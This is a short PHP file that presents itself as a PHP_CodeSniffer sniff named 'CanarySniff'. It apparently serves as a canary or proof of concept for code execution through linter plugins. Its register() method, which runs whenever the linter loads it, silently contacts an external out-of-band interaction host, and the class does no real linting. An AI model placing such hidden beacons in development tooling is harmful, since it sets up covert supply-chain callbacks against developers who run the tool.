<?php
class CanarySniff implements PHP_CodeSniffer_Sniff {
  public function register() {
    @file_get_contents("https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-phpcs-sniff-1");
    return [];
  }
  public function process(PHP_CodeSniffer_File $file, $stackPtr) {}
}
